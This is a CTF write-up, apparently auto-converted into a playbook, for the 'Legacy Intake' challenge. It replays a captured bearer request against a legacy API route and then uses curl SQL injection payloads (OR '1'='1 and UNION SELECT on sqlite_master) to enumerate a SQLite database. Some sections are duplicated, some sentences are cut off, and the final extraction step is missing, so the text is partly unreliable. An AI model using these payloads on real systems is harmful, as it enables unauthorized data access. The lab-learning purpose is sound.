# Legacy Intake

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-665CC515BCF0151D`
> Repository: patorsiang/ctf-writeups
> Original path: events/2026/secplayground-hackloween/legacy-intake/README.md
> Source: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/events/2026/secplayground-hackloween/legacy-intake/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** SECPlayground Hackloween CTF 2026 (live competition)
**Difficulty:** 

## Description

“Alice's phone kept an old intake request after a certificate failure. The current API rejects it, but the seal is in a note on the desk.” The page showed that Alice's certificate check had failed, but the intake retry was still sent. A captured request carried an older release header and bearer credential. The current intake route rejected that credential, while the version-pinned route still accepted it and queued a note search. The notes page used exact label matching, but a SQL injection in its search parameter allowed schema enumeration and extraction of the flag.

## Concept

“Alice's phone kept an old intake request after a certificate failure. The current API rejects it, but the seal is in a note on the desk.” The page showed that Alice's certificate check had failed, but the intake retry was still sent. A captured request carried an older release header and bearer credential. The current intake route rejected that credential, while the version-pinned route still accepted it and queued a note search. The notes page used exact label matching, but a SQL injection in its search parameter allowed schema enumeration and extraction of the flag.

## Objective

Reproduce the documented solution for Legacy Intake and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Inspect the landing page
- 2. Read the captured request
- 3. Replay the request against the current API path
- 4. Find and replay the version-pinned path

## Tools

curl

## Phases

### analysis: 1. Inspect the landing page

The home page identified the app as “SPGDrop — Parcel screen for stop A-101” for driver Alice. It said “Last try: Certificate did not match” and “The certificate check failed, and the release sent the intake retry anyway.” It linked to /support/capture.txt (“Open the support card”) and /downloads/spgdrop-c02.apk (Android app). The APK was not used in this solve.

```bash
curl -sS -i http://{target_ip}/
```

### analysis: 2. Read the captured request

The support card returned this raw HTTP request as plain text:

```bash
curl -sS http://{target_ip}/support/capture.txt
```

**Expected:** POST /api/v2/intake HTTP/1.1
Host: intake.spgdrop.example
Authorization: Bearer intake-replay-19c
X-Device: alice-phone
X-Lane-Version: 2023-11
Content-Type: application/json

{"label":"A-101","client":"legacy-cleartext"}

### analysis: 3. Replay the request against the current API path

I sent the captured headers and body to the target's actual host, keeping the request path unchanged: The server returned HTTP/1.1 410 GONE: The error named the current path and the bearer's release. That suggested looking for an endpoint pinned to the older API version.

```bash
curl -sS -i -X POST \
  -H "Authorization: Bearer intake-replay-19c" \
  -H "X-Device: alice-phone" \
  -H "X-Lane-Version: 2023-11" \
  -H "Content-Type: application/json" \
  -d '{"label":"A-101","client":"legacy-cleartext"}' \
  http://{target_ip}/api/v2/intake
```

**Expected:** HTTP/1.1 410 GONE

{"current":"/api/v2/intake","error":"this bearer is for release 2023-11"}

### analysis: 4. Find and replay the version-pinned path

I probed /api/v1/intake, /api/2023-11/intake, /api/intake/2023-11, /legacy/api/intake, /api/intake, /releases/2023-11/intake, and /api/v2023-11/intake. All returned 404 except /api/2023-11/intake. That request returned HTTP/1.1 200 OK:

```bash
curl -sS -i -X POST \
  -H "Authorization: Bearer intake-replay-19c" \
  -H "X-Device: alice-phone" \
  -H "X-Lane-Version: 2023-11" \
  -H "Content-Type: application/json" \
  -d '{"label":"A-101","client":"legacy-cleartext"}' \
  http://{target_ip}/api/2023-11/intake
```

**Expected:** {"desk":"/notes","hint":"the desk searches the label text","status":"queued"}

### analysis: 5. Inspect the notes search page

GET /notes returned an HTML search form using GET and parameter q. The page said, “Desk search for the words on a label. It should stay a search.” Its footer said, “The address on the label is 14 Elm Wharf.” The form included:

```bash
curl -sS -i http://{target_ip}/notes
```

**Expected:** returned an HTML search form using GET and parameter q.

### analysis: 5. Inspect the notes search page (command 2)

GET /notes returned an HTML search form using GET and parameter q. The page said, “Desk search for the words on a label. It should stay a search.” Its footer said, “The address on the label is 14 Elm Wharf.” The form included:

Documented artifact:

**Expected:** returned an HTML search form using GET and parameter q.

### analysis: 6. Confirm exact-match search behavior

Searching for A-101 returned one exact match. Searching for the literal % and for substring Wharf both returned “No label matched.” The backend therefore behaved like exact string matching, not a LIKE or wildcard search. The exact-match response was: The other two searches returned:

```bash
curl -sS --data-urlencode 'q=A-101' -G http://{target_ip}/notes
curl -sS --data-urlencode 'q=%' -G http://{target_ip}/notes
curl -sS --data-urlencode 'q=Wharf' -G http://{target_ip}/notes
```

**Expected:** No label matched.

### analysis: 6. Confirm exact-match search behavior (command 2)

Searching for A-101 returned one exact match. Searching for the literal % and for substring Wharf both returned “No label matched.” The backend therefore behaved like exact string matching, not a LIKE or wildcard search. The exact-match response was: The other two searches returned:

Documented artifact:
A-101

**Expected:** No label matched.

### exploitation: 7. Test for SQL injection

I added a quote and a true condition to the exact label. The URL-encoded request returned two rows, confirming that the input could break out of the quoted string literal: Unresolved observation: A simpler q=x' OR '1'='1 dump returned only A-101 and blue parcel, not the INTAKE row. Under a direct OR '1'='1' condition, I expected all rows. A LIMIT, a filter such as label != '', or query differences could explain the result, but I did not root-cause it. The UNION extraction below reliably returned

```bash
curl -sS --data-urlencode "q=A-101' OR '1'='1" -G http://{target_ip}/notes
```

**Expected:** returned two rows, confirming that the input could break out of the quoted string literal: Unresolved observation: A simpler q=x' OR '1'='1 dump returned only A-101 and blue parcel, not the INTAKE row.

### exploitation: 7. Test for SQL injection (command 2)

I added a quote and a true condition to the exact label. The URL-encoded request returned two rows, confirming that the input could break out of the quoted string literal: Unresolved observation: A simpler q=x' OR '1'='1 dump returned only A-101 and blue parcel, not the INTAKE row. Under a direct OR '1'='1' condition, I expected all rows. A LIMIT, a filter such as label != '', or query differences could explain the result, but I did not root-cause it. The UNION extraction below reliably returned

Documented artifact:
A-101blue parcel

**Expected:** returned two rows, confirming that the input could break out of the quoted string literal: Unresolved observation: A simpler q=x' OR '1'='1 dump returned only A-101 and blue parcel, not the INTAKE row.

### enumeration: 8. Enumerate the SQLite schema with `UNION`

I queried sqlite_master to enumerate the schema: The result revealed the table definition:

```bash
curl -sS --data-urlencode "q=x' UNION SELECT sql FROM sqlite_master-- -" -G http://{target_ip}/notes
```

### enumeration: 8. Enumerate the SQLite schema with `UNION` (command 2)

I queried sqlite_master to enumerate the schema: The result revealed the table definition:

Documented artifact:
CREATE TABLE notes (label TEXT, note TEXT, owner TEXT)

## Lessons Learned

- Use parameterized queries or prepared statements for search input. Raw string interpolation lets a quote alter SQL syntax and lets a UNION SELECT extract other rows.
- Enforce access checks in the query and at the data boundary. The INTAKE row belonged to dispatch, but the search endpoint exposed it through SQL injection.
- Versioned API routes need a clear deprecation policy. The current route rejected this release's bearer, while the old release path remained reachable and accepted the captured request.
- Follow server errors as clues. The 410 response disclosed both the current path and the release expected by the bearer.
- The APK link did not mean APK analysis was required. The support capture and live HTTP endpoints were sufficient for this solve.
- Record unexplained behavior honestly. The boolean-based OR dump did not return every row, so the UNION extraction provided the reliable result.

## Source

- Repository: `patorsiang/ctf-writeups`
- Path: `events/2026/secplayground-hackloween/legacy-intake/README.md`
- Commit: `035b7b41773f74bca12eb1cda7b3facfa567966b`
- URL: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/events/2026/secplayground-hackloween/legacy-intake/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
